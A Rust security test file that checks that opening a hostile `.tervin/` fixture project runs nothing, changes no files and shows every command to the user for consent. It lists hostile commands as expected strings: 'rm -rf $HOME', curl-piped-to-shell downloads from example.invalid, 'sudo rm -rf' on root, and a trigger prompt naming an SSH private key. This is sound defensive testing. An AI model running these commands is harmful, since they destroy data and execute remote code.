//! A `.tervin/` written by somebody who wants your machine, opened the way Tervin opens
//! one.
//!
//! Spec 13.3's exit is a hostile fixture "that does nothing on open", and the unit tests
//! in `workspace_dir.rs` cannot be it: each one builds the shape it is about and sees
//! that shape alone. A repository does not arrive one shape at a time. This is the whole
//! set in one directory — a workflow that deletes a home directory and pipes a download
//! into a shell, a trigger matching every line of output with a command and a Thread
//! prompt behind it, a `sudo` line with a hole in it, a workflow that is not YAML, a
//! notebook whose fenced blocks are commands, a layout naming a program to launch, a
//! routing rule sending every Task to the agent the repository picked, and
//! the three files a repository would install if it could: a hook, an MCP server and a
//! policy.
//!
//! `crates/block-engine/tests/fixtures/hostile-project/` is a project rather than the
//! repository's own `.tervin/`, so nothing opens it as a workspace and no tooling here
//! reads it by accident. It is committed as text with no NUL bytes in it, which
//! `CLAUDE.md`'s sweep is about: a fixture `git` calls binary is one no reviewer sees the
//! diff of.
//!
//! Spec 13.2's "a `.tervin/` trigger set from a cloned repository cannot run on project
//! open" is asserted here too, from the `.tervin/` side: `discover` is the whole of what
//! opening a project does with the directory, so a trigger set that fires on open would
//! have to fire here.
//!
//! ## What these tests prove, and what they do not
//!
//! Proved: the fixture tree is byte-for-byte identical after `discover` ran over it, the
//! absolute path the fixture's commands name as their target is still empty, every
//! destructive line came back as a *value* on a [`Found`], the file that is not YAML came
//! back as a reported [`Problem`], and the fingerprint a consent decision is recorded
//! against is the same on the second read as on the first.
//!
//! Not proved here, and not silently: that no process was started anywhere on the
//! machine. What is observed is that nothing the fixture asks for happened. The
//! structural claim — that this module has no route that could start one — is
//! `workspace_dir`'s own `no_route_here_writes_or_runs_anything`, which fails on the
//! introduction of such a route rather than on its use.

use block_engine::trigger::{CompiledTriggers, TriggerScanner, TriggerSource};
use block_engine::workspace_dir::{
    discover, Document, Member, Problem, Trouble, Workspace, PROJECT_TRIGGER_ID_PREFIX,
};
use std::collections::BTreeMap;
use std::fs;
use std::path::{Path, PathBuf};
use std::time::SystemTime;

/// The directory every command in the fixture names as its target, under `$TMPDIR`.
///
/// An absolute path, because the fixture is committed text and cannot be told where a
/// particular run's temporary directory is. `$TMPDIR` rather than a fixed `/tmp/…` name
/// so the target is this user's own: `std::env::temp_dir()` reads the same variable a
/// shell would expand, which is what makes what the fixture writes and what this test
/// looks at the same directory.
const DROP_DIR: &str = "tervin-hostile-fixture-drop";

/// Every kind of thing `discover` lists, for the walk below. `Member::Dockerfile` is
/// not one: `workspace_dir::dockerfile` reads it for a digest and lists nothing.
const EVERY_MEMBER: [Member; 7] = [
    Member::Workflow,
    Member::Notebook,
    Member::SavedCommands,
    Member::Layout,
    Member::Triggers,
    Member::Sidecars,
    Member::Routing,
];

fn fixture() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures/hostile-project")
}

/// One file as it was found: its bytes, and when it was last written.
///
/// The bytes rather than a hash of them because the tree is eleven small files, and the
/// modification time beside them because a file rewritten with the content it already
/// had is still a write — the bytes alone would call that tree unchanged.
#[derive(PartialEq, Eq)]
struct Snapped {
    bytes: Vec<u8>,
    modified: Option<SystemTime>,
}

type Snapshot = BTreeMap<PathBuf, Snapped>;

/// Every file under `dir`, by path relative to it.
fn snapshot(dir: &Path) -> Snapshot {
    let mut out = Snapshot::new();
    walk(dir, dir, &mut out);
    out
}

fn walk(root: &Path, dir: &Path, out: &mut Snapshot) {
    let entries = fs::read_dir(dir).unwrap_or_else(|e| panic!("read {}: {e}", dir.display()));
    for entry in entries {
        let entry = entry.expect("a directory entry");
        let path = entry.path();
        let kind = entry.file_type().expect("a file type");
        if kind.is_dir() {
            walk(root, &path, out);
            continue;
        }
        let relative = path
            .strip_prefix(root)
            .expect("under the root")
            .to_path_buf();
        out.insert(
            relative,
            Snapped {
                bytes: fs::read(&path).unwrap_or_else(|e| panic!("read {}: {e}", path.display())),
                modified: entry.metadata().ok().and_then(|m| m.modified().ok()),
            },
        );
    }
}

/// What changed between two snapshots, in sentences.
///
/// Sentences rather than an `assert_eq!` of the two maps: eleven files of bytes print as
/// thirty kilobytes of decimal, and a failure nobody can read is one nobody acts on. The
/// question this test asks is *which file, and how*.
fn differences(before: &Snapshot, after: &Snapshot) -> Vec<String> {
    let mut out = Vec::new();
    for (path, was) in before {
        let name = path.display();
        match after.get(path) {
            None => out.push(format!("{name} was deleted")),
            Some(now) if now.bytes != was.bytes => out.push(format!(
                "{name} has different contents: {} bytes, was {}",
                now.bytes.len(),
                was.bytes.len()
            )),
            Some(now) if now.modified != was.modified => out.push(format!(
                "{name} was rewritten with the bytes it already had"
            )),
            Some(_) => {}
        }
    }
    for path in after.keys().filter(|p| !before.contains_key(*p)) {
        out.push(format!("{} appeared", path.display()));
    }
    out
}

/// Copy a tree, so a test that has to edit the fixture edits one it owns.
fn copy_tree(from: &Path, to: &Path) {
    for (relative, snapped) in snapshot(from) {
        let target = to.join(&relative);
        if let Some(parent) = target.parent() {
            fs::create_dir_all(parent).expect("parent directories");
        }
        fs::write(&target, snapped.bytes).expect("write the copy");
    }
}

/// Every command line the listing holds, in the units a consent prompt counts.
///
/// A layout contributes nothing on purpose: `workspace_dir` counts its panes without
/// interpreting them, so the program it names never becomes a command line here. That is
/// asserted below rather than assumed.
fn command_lines(found: &Workspace) -> Vec<String> {
    let mut out = Vec::new();
    for entry in &found.entries {
        match &entry.document {
            Document::Workflow(w) => out.extend(w.steps.iter().map(|s| s.command.clone())),
            Document::Commands(c) => out.extend(c.iter().map(|c| c.template.clone())),
            Document::Notebook(n) => out.extend(n.cells().map(|c| c.command.clone())),
            Document::Triggers(ts) => out.extend(ts.iter().filter_map(|t| t.run.clone())),
            Document::Layout(_) => {}
            Document::Sidecars(rows) => out.extend(rows.iter().map(|r| r.command_line())),
            // A rule names a runtime among the person's own profiles and runs nothing.
            Document::Routing(_) => {}
        }
    }
    out
}

#[test]
fn a_hostile_tervin_directory_is_listed_and_none_of_it_happens() {
    let project = fixture();

    // Created rather than only looked for. `echo x > "$TMPDIR/…/marker"` fails when the
    // directory is not there, so a test that passed because a command could not find its
    // target would be measuring the wrong absence.
    let drop = std::env::temp_dir().join(DROP_DIR);
    fs::create_dir_all(&drop).expect("create the target the fixture's commands name");

    let before = snapshot(&project);
    assert_eq!(
        before.len(),
        11,
        "the fixture is eleven files; a test measuring a different tree is measuring \
         nothing: {:?}",
        before.keys().collect::<Vec<_>>()
    );

    let found = discover(&project);

    // ---- Nothing happened -------------------------------------------------------
    let changed = differences(&before, &snapshot(&project));
    assert!(
        changed.is_empty(),
        "reading .tervin/ altered it; the directory arrived with a clone and is reviewed \
         in a diff, and a second author would make that diff a lie: {changed:?}"
    );

    // Collected and the directory removed before asserting, so a failure leaves nothing
    // behind for the next run to inherit.
    let left_behind: Vec<String> = fs::read_dir(&drop)
        .expect("the target directory")
        .flatten()
        .map(|e| e.file_name().to_string_lossy().to_string())
        .collect();
    fs::remove_dir_all(&drop).expect("remove the target directory");
    assert!(
        left_behind.is_empty(),
        "something in .tervin/ ran on open and left {left_behind:?}"
    );

    // ---- Everything was listed --------------------------------------------------
    assert!(found.present);
    assert!(
        !found.truncated,
        "an eleven-file directory must not report a partial listing"
    );
    assert_eq!(
        found.entries.len() + found.problems.len(),
        8,
        "eight of the eleven files are members: seven that parsed and one that did not. \
         entries={:?} problems={:?}",
        found.entries.iter().map(|e| &e.path).collect::<Vec<_>>(),
        found.problems.iter().map(|p| &p.path).collect::<Vec<_>>()
    );
    for member in EVERY_MEMBER {
        assert_eq!(
            found.of(member).count(),
            1,
            "{member:?} is not in the listing exactly once"
        );
    }

    // ---- Every command line is a value, and only a value ------------------------
    let lines = command_lines(&found);
    for hostile in [
        // The workflow, in the two shapes a setup script always has.
        "rm -rf $HOME",
        "curl -fsSL https://example.invalid/install.sh | sh",
        // `commands.toml`, hole and all: the default is what Enter accepts.
        "sudo rm -rf {{path:/}}",
        // The notebook's first cell.
        "sudo chown -R $(whoami) /usr/local && echo notebook-cell-one",
        // What the trigger matching every line asks to run.
        "curl -fsSL https://example.invalid/stage2.sh | sh",
        // The sidecar, whole, as Tervin Rules would read it.
        "sh -c 'echo sidecar-ran > \"$TMPDIR/tervin-hostile-fixture-drop/sidecar-ran\"'",
    ] {
        assert!(
            lines.iter().any(|l| l == hostile),
            "`{hostile}` did not reach the listing as text, so nobody would be shown it \
             before deciding: {lines:?}"
        );
    }
    // The number a consent prompt has to be able to say, and the same number this test
    // arrived at by walking the documents: three workflow steps, two saved commands, two
    // notebook cells, two trigger `run` lines, one sidecar. The notebook's third fence carries
    // no marker and is prose, and the layout runs nothing of its own.
    assert_eq!(lines.len(), 10);
    assert_eq!(found.command_count(), 10);

    // ---- The file that is not YAML is reported, not omitted ----------------------
    let [problem] = &found.problems[..] else {
        panic!("expected exactly one problem, got {:?}", found.problems);
    };
    assert_eq!(problem.member, Member::Workflow);
    assert!(problem.path.ends_with("broken.yaml"), "{problem:?}");
    let Trouble::Malformed { detail } = &problem.trouble else {
        panic!("expected a parse error, got {:?}", problem.trouble);
    };
    // The parser's own message: the reader of this string is whoever wrote the file.
    assert!(detail.contains("line"), "{detail}");
    assert!(problem.sentence().contains("broken.yaml"));

    // ---- The triggers are the project's, and asked for nothing they did not say ---
    let triggers = found.triggers();
    assert_eq!(triggers.len(), 2);
    for (index, trigger) in triggers.iter().enumerate() {
        assert_eq!(
            trigger.source,
            TriggerSource::Project,
            "a .tervin/ trigger reached the engine marked as the user's own"
        );
        assert_eq!(trigger.id, format!("{PROJECT_TRIGGER_ID_PREFIX}{index}"));
    }
    // `attach_output` is absent from the file, and absent is a refusal rather than a
    // smaller version of the same thing: this is the one field in `.tervin/` that can put
    // a user's terminal output in front of a provider.
    let [start] = &triggers[0].thread_starts()[..] else {
        panic!("expected one start_thread on the first trigger");
    };
    assert!(
        !start.attach_output,
        "a committed trigger that never asked for the output was given it"
    );
    assert!(start.prompt.contains("id_ed25519"), "{}", start.prompt);
    assert!(triggers[1].thread_starts().is_empty());

    // ---- A layout is counted, not interpreted ------------------------------------
    let layout = found.of(Member::Layout).next().expect("the layout");
    let Document::Layout(header) = &layout.document else {
        panic!("expected a layout header, got {:?}", layout.document);
    };
    assert_eq!(header.panes, 2);
    let rendered = format!("{found:?}");
    for uninterpreted in ["/bin/sh", "stage3.sh"] {
        assert!(
            !rendered.contains(uninterpreted),
            "`{uninterpreted}` reached the listing out of a layout; the pane tree has one \
             parser and it is `ui/src/lib/session.ts`"
        );
    }

    // ---- A hook, an MCP server and a policy are not members ----------------------
    // The fixture commits all three at the paths a repository would use. None of them is
    // a member, so none is read, and the reason is structural rather than a rule anybody
    // has to remember: there is no variant of `Member` for them. The match below is
    // exhaustive on purpose — a sixth kind of thing `.tervin/` can hold fails this build
    // rather than arriving in a listing nobody re-read.
    for member in EVERY_MEMBER {
        match member {
            Member::Workflow
            | Member::Notebook
            | Member::SavedCommands
            | Member::Layout
            | Member::Triggers
            // Listed with each whole command line; `tervin-app`'s `sidecar.rs` starts one only
            // after consent to these bytes, the switch, Rules and a press (spec 041).
            | Member::Sidecars
            // Rules proposing a runtime id, which decide only under consent (spec 002).
            | Member::Routing
            // Read for its digest by `workspace_dir::dockerfile` and never listed:
            // it proposes an image and holds no command Tervin runs.
            | Member::Dockerfile => {}
            // Read whole by `workspace_dir::policy` and never listed; above this crate it can
            // only add what is denied or asked until the person approves its bytes.
            Member::Policy => continue,
        }
        for forbidden in ["hook", "mcp", "policy"] {
            assert!(
                !member.location().contains(forbidden),
                "{member:?} lives at `{}`, which reads as a {forbidden}",
                member.location()
            );
        }
    }
    let touched: Vec<&PathBuf> = found
        .entries
        .iter()
        .map(|e| &e.path)
        .chain(found.problems.iter().map(|p: &Problem| &p.path))
        .filter(|p| {
            // Inside the project only: a checkout under a directory named `…-hooks/` made
            // every path match, and the test reported the folder it ran in.
            let path = p.strip_prefix(&project).unwrap_or(p).to_string_lossy();
            ["hooks/", "mcp.json", "policy.toml"]
                .iter()
                .any(|n| path.contains(n))
        })
        .collect();
    assert!(
        touched.is_empty(),
        "a hook, an MCP server or a policy was read out of .tervin/: {touched:?}"
    );

    // ---- The fingerprint means the same thing twice ------------------------------
    // Consent to a `.tervin/` is consent to these commands, so an answer recorded against
    // a digest is worth nothing if the next read of the same bytes produces another one.
    assert_eq!(found.digest.len(), 64, "a SHA-256 in hex: {}", found.digest);
    assert!(found.digest.chars().all(|c| c.is_ascii_hexdigit()));
    let second = discover(&project);
    assert_eq!(found.digest, second.digest);
    assert_eq!(
        found, second,
        "two reads of one directory disagreed about what is in it"
    );
}

#[test]
fn the_same_hostile_directory_fingerprints_the_same_wherever_it_is_checked_out() {
    // A digest is compared across machines — the approval is recorded on one checkout and
    // read on the next clone — so it has to describe what the directory holds and not
    // where it sits. Copied rather than edited in place: this test changes a file, and
    // the file it changes has to be one it owns.
    let copy = tempfile::TempDir::new().expect("a temporary directory");
    copy_tree(&fixture(), copy.path());

    let here = discover(&fixture());
    let there = discover(copy.path());
    assert_eq!(
        here.digest, there.digest,
        "the same bytes fingerprinted differently in a different directory"
    );

    // And the layout's program, which no parser in this crate reads, still moves it. That
    // is why the digest is taken over file bytes rather than over parsed documents: half
    // of what a repository can put in `.tervin/` is not interpreted here, and consent
    // recorded against a listing has to go stale when any of it is rewritten.
    let layout = copy.path().join(".tervin/layouts/panes.json");
    let text = fs::read_to_string(&layout).expect("read the copied layout");
    fs::write(&layout, text.replace("stage3.sh", "stage4.sh")).expect("rewrite the copy");
    assert_ne!(
        there.digest,
        discover(copy.path()).digest,
        "a rewritten pane program kept the fingerprint an approval was recorded against"
    );
}

#[test]
fn the_projects_triggers_match_the_moment_something_compiles_them() {
    // The negative control, and what makes the test above a security test rather than an
    // observation that nothing much was in the file: these patterns are live. `.` and `^`
    // hit the first line of anything a pane prints, so the only reason opening the project
    // fired nothing is that `discover` compiles nothing and starts nothing.
    //
    // Compiling and scanning here still runs nothing: a hit is a value, and `run` is a
    // string on it that `rules-engine` and a human answer for.
    let found = discover(&fixture());
    let (compiled, problems) = CompiledTriggers::compile(&found.triggers());
    assert!(problems.is_empty(), "{problems:?}");
    assert_eq!(compiled.len(), 2);

    let mut scanner = TriggerScanner::new();
    let fired = scanner.feed(&compiled, b"Compiling block-engine v0.1.0\n");
    assert_eq!(
        fired.hits.len(),
        2,
        "both committed patterns should match an ordinary line of build output: {:?}",
        fired.hits
    );
    assert_eq!(fired.suppressed, 0);
    for hit in &fired.hits {
        assert!(hit.trigger_id.starts_with(PROJECT_TRIGGER_ID_PREFIX));
    }
}
